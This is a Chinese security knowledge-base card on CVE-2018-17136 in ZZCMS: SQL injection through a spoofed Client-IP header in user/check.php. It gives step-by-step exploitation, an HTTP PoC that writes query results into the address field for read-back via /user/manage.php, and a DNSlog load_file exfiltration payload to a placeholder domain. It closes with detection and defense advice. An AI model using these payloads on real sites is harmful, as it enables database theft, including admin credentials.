---
id: web-generic-sqli-zzcms-check-getip-client-ip-form-readback
title: ZZCMS user/check.php 用 getip() 拼 SQL：Client-IP 头伪造即可注入（所有 include check.php 的页面）；无回显时借 /user/manage.php 表单回显，UPDATE address=(select …) 把查询结果写库读回
type: scenario
domain: web
path: web/generic/sqli
technique: zzcms-check-getip-client-ip-sqli-form-update-readback
tags:
- php
- cms
- zzcms
- sqli
- http-header
- client-ip
- getip
- update
- form-readback
cve:
- CVE-2018-17136
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1427
  verified_at: '2026-12-20T14:37:04+08:00'
  notes: 已对照原文核对（原文 15 张截图均为外链 qiniu 未归档，正文文字完整）：CVE-2018-17136，user/check.php 第 19 行 getip() 拼 SQL、inc/function.php 约 100 行 getip 不过滤、Client-IP 头伪造、所有包含 check.php 的页面受影响、无回显时经 /user/manage.php 表单回显 UPDATE address=(select database()) 写库读回，均与原文一致；卡片已如实注明注入语句精确上下文不可见（基于利用方式的推断有标注）。dedup_review 核对成立：既有 logincheck 卡（cos 0.9476）是 user/logincheck.php 登录字段与 X-Forwarded-For 注入 UPDATE loginip，本卡为 check.php/Client-IP + manage.php 表单回显读回，入口与利用链不同，互链保留。cve=[CVE-2018-17136] 与原文一致；原文仅称 8.2 已存在、8.3 复现，未给受影响区间，未设 affected_versions；domain=web 与 path 一致；非 DoS。
url: /docs/web/generic/sqli/web-generic-sqli-zzcms-check-getip-client-ip-form-readback/
draft: false
kb_aliases:
- CVE-2018-17136
- zzcms check.php SQL 注入
- getip Client-IP 注入
- manage.php 表单回显注入
- UPDATE 子查询写库回显
- check.php 包含注入
---

## 一句话结论

ZZCMS 的 `user/check.php`（几乎被所有前台页面 include）第 19 行 SQL 直接拼接 `getip()` 的返回值；而 `getip()`（`inc/function.php` 约 100 行）不校验、不过滤地信任 `Client-IP` 请求头——攻击者在 HTTP 头里伪造 `Client-IP` 即可注入。该处无直接回显，但 `/user/manage.php` 包含 `check.php` 且在表单中回显用户数据：用注入的 UPDATE 把查询结果写进 `address` 等字段（如 `address=(select database())`），刷新表单即可读回。

## 原理

- **getip() 盲信请求头**：`inc/function.php` 中 getip() 读取 `Client-IP` 等 HTTP 头作为「用户 IP」，不做格式判断、不过滤，直接返回；`$_SERVER` 类数据也不在 CMS 全局过滤（`inc/stopsqlin.php` 只处理 GET/POST/COOKIE）范围内。
- **check.php 把 getip() 拼进 SQL**：`user/check.php` 第 19 行的 SQL 语句使用了 getip()（原文截图未归档，具体语句形式不可见；从利用方式看该语句是 UPDATE 一类、可直接改写库中字段）。字符串拼接 + 未过滤输入 → SQL 注入。
- **面广**：check.php 是所有前台登录态检查的公共文件，任何 include 了它的页面都带此注入点（原文：「该漏洞存在于所有包含了 check.php 的页面」），且 8.2 版本就已存在。
- **回显技巧（表单回显）**：check.php 所在页面通常不回显 SQL 结果；但 `/user/manage.php` 也 include `check.php`，且把当前用户资料（含 address 等）填进表单回显。于是利用该 UPDATE 注入把子查询结果写入自己的字段——`address=(select database())`——再访问 manage.php，从表单里直接读出数据库名等数据，把「无回显」变成「有回显」，无需盲注或 DNSlog。
- **为什么成立**：过滤层只看 GET/POST/COOKIE，漏了请求头；SQL 拼接不参数化；业务又把可写的用户字段原样回显到页面，等于给了攻击者一个「写库→读库」的外带通道。

## 触发条件

- 目标为含该问题的 ZZCMS 版本（原文：8.3 及自 8.2 起），`getip()` 信任 `Client-IP` / X-Forwarded-For 等请求头且无格式校验。
- 攻击者请求能被目标直接收到（未被前置代理剥离/改写 Client-IP 头）。
- 需要一个本身的回显载体：原文用 `/user/manage.php`（包含 check.php 且表单回显当前用户字段）；或改用盲注/DNSlog 外带。

## 利用步骤

1. 在任意 include check.php 的页面请求头加 `Client-IP: 1.2.3.4'`，观察报错/状态变化（或盲注时间差）确认注入。
2. 登录任意账号（或利用该注入）并访问 `/user/manage.php`：确认页面包含 check.php 且表单回显 address 等字段。
3. 构造 UPDATE 型注入，把子查询写进自己的可回显字段，如 `address=(select database())`。
4. 刷新 manage.php 表单读回字段值，得到数据库名；换其它子查询（表名、列名、管理员口令）重复步骤 3-4 逐项外带。
5. 需要无交互外带时可改走盲注/DNSlog（load_file 需 FILE 权限）。

## PoC

```http
GET /user/manage.php HTTP/1.1
Host: target
Cookie: <你的登录 Cookie>
Client-IP: 1.2.3.4' , address=(select database())-- -
```

```text
# 随后刷新 /user/manage.php 的「地址」字段，应显示当前数据库名；
# 将 (select database()) 换成 (select ... ) 重复读写即可逐项外带。
# 注：原文未给出注入语句的精确上下文（截图未归档），Client-IP 的具体闭合写法需按目标 SQL 调整。
```

```text
# 无回显场景的替代外带（原文提及）：布尔/时间盲注，或 MySQL DNSlog：
#   ... and load_file(concat('\\\\',(select hex(...)),'.dnslog.example'))
# load_file 需要 FILE 权限；域名只接受合法字符，故先 hex 编码。
```

## 变体与关联

- 关联：[[web-generic-sqli-zzcms-logincheck-getip-xff-update-injection]]（同一 `getip()` 根因：logincheck.php 经 `X-Forwarded-For` 注入 UPDATE loginip，可 sqlmap 拖库；本卡入口是 check.php 公共包含文件，且给出「UPDATE 写库 + manage.php 表单回显」这条无回显变有回显的利用链）。
- 关联：[[web-generic-sqli-zzcms-top-http-host-userdomain-union]]（同为请求头（Host）绕过 stopsqlin 全局过滤的另一条 zzcms 注入）。
- 变体：同一 getip() 头信任还可能出现在其它 zzcms 文件（logincheck、check 等）；请求头也可换 `X-Forwarded-For`（getip 的检查顺序）。
- 边界：前置 WAF/代理若覆盖 Client-IP 头则注入失效；`$_SERVER` 头注入依赖请求直达。

## 检测与防御

- 检测：请求头 `Client-IP`/`X-Forwarded-For` 中出现引号、括号、`select`、`update`、`sleep` 等 SQL 特征；update/select 语句中出现 header 来源的非 IP 值；WAF 规则覆盖请求头。
- 防御：SQL 参数化/预处理，不拼接头值；对 getip() 返回值做严格 IP 格式校验；全局过滤扩展到 `$_SERVER` 相关字段但不是根本解；对用户资料字段的写入做字段白名单（禁止任意列更新）。
